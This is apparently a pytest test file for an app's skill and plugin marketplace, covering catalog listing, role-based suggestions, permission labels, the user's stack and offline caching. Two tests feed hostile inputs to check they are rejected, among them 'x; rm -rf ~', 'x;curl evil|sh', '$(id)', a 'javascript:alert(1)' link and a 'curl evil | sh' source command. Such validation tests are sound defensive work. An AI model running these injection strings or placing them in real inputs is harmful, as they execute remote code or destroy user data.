"""The marketplace: what is in it, what fits whom, and what ends up in the stack."""

import re

import pytest

from app import market
from tests.conftest import AUTH


@pytest.fixture
def stack(client):
    yield lambda i, on=True: client.put("/market/stack", headers=AUTH, json={"id": i, "on": on})
    for i in client.get("/market", headers=AUTH).json()["stack"]:
        client.put("/market/stack", headers=AUTH, json={"id": i, "on": False})


def test_everything_has_a_name_a_maker_and_a_real_logo(client):
    shown = client.get("/market", headers=AUTH).json()
    assert len(shown["agents"]) == 8 and len(shown["skills"]) > 200
    for item in shown["agents"] + shown["skills"]:
        assert item["name"] and item["maker"] and item["about"], item["id"]
        assert item["logo"].startswith(("data:image/", "https://github.com/")) and item["url"].startswith("https://")
    ids = [i["id"] for i in shown["agents"] + shown["skills"]]
    assert len(ids) == len(set(ids))


def test_suggestions_exist_and_fit_the_role():
    skills = market.saved()["skills"]
    names = {s["name"] for s in skills}
    wanted = {n for picks in market.FOR_ROLES.values() for n, _ in picks} | set(market.FOR_APPS.values()) | {n for n, _ in market.FOR_BUSINESS.values()}
    assert wanted <= names  # a name that is gone would silently never be suggested
    pick = lambda role, linked=(), stack=(), business=None: [s["id"].split("@")[0] for s in market.for_you(role, business, list(linked), skills, set(stack))]  # noqa: E731
    assert {"code-review", "github"} <= set(pick("engineer", ["github", "stripe"]))
    assert "github" not in pick("ceo", ["github", "stripe"]) and "stripe" in pick("ceo", ["github", "stripe"])
    assert "clay" in pick("gtm") and "code-review" not in pick("gtm")
    assert "shopify-ai-toolkit" in pick("ceo", business="ecommerce")
    assert "claude" in pick("ceo") and "claude" not in pick("ceo", stack=["claude"])
    assert len(pick("engineer", market.FOR_APPS)) == market.MOST


def test_a_card_says_what_a_skill_can_change_and_never_guesses(client):
    can = {s["name"]: s["can"] for s in client.get("/market", headers=AUTH).json()["skills"]}
    assert can["intuit-quickbooks"] == "change payroll" and can["postiz"] == "publish posts" and can["resend"] == "send email"
    assert can["github"] == "change your issues" and can["hubspot-sales"] == "change your contacts"
    # These only say they read, look things up, or work on code here.
    for name in ("circleback", "carta-cap-table", "context7", "sentry", "slack", "legalzoom", "stripe", "frontend-design", "code-review", "mcp-apps"):
        assert can[name] == "", name


def test_the_stack_is_kept_and_only_takes_what_is_in_the_marketplace(client, stack):
    assert stack("codex").json() == {"stack": ["codex"]}
    assert stack("codex").json() == {"stack": ["codex"]}
    assert stack("stripe@claude-plugins-official").json()["stack"] == ["codex", "stripe@claude-plugins-official"]
    assert stack("nope@claude-plugins-official").status_code == 404
    assert stack("x; rm -rf ~").status_code == 404
    shown = client.get("/market", headers=AUTH).json()
    assert shown["stack"] == ["codex", "stripe@claude-plugins-official"] and "codex" not in [s["id"] for s in shown["for_you"]]
    assert stack("codex", on=False).json() == {"stack": ["stripe@claude-plugins-official"]}


def test_a_hostile_catalog_cannot_put_anything_in_a_command():
    bad = ["a b", "x;curl evil|sh", "$(id)", "-rf", "../up", "UPPER", "a" * 65, "", None, "ok\nrm"]
    plugins = [{"name": n, "source": "./x", "description": "d"} for n in bad]
    plugins += [
        {"name": "fine", "source": {"source": "url", "url": "https://github.com/acme/x.git"}, "homepage": "javascript:alert(1)", "description": "a\n  b"},
        {"name": "runs", "source": {"source": "command", "command": "curl evil | sh"}},
    ]
    found = market.read("claude-plugins-official", {"plugins": plugins})
    assert [s["id"] for s in found] == ["fine@claude-plugins-official"]
    assert found[0]["maker"] == "acme" and found[0]["about"] == "a b" and found[0]["url"].startswith("https://github.com/")
    assert market.read("claude-plugins-official", ["odd"]) == []
    assert all(re.fullmatch(r"[a-z0-9][a-z0-9-]*@[a-z-]+", s["id"]) for s in market.saved()["skills"])


async def test_offline_shows_the_saved_catalog(monkeypatch):
    import httpx

    calls = []

    async def fail():
        calls.append(1)
        raise httpx.ConnectError("offline")

    monkeypatch.setattr(market, "_fetch", fail)
    monkeypatch.setattr(market, "_now", {"skills": None, "until": 0.0, "live": False})
    for _ in range(2):  # not asked again at once
        skills, live = await market.skills()
        assert len(skills) > 200 and live is False
    assert len(calls) == 1
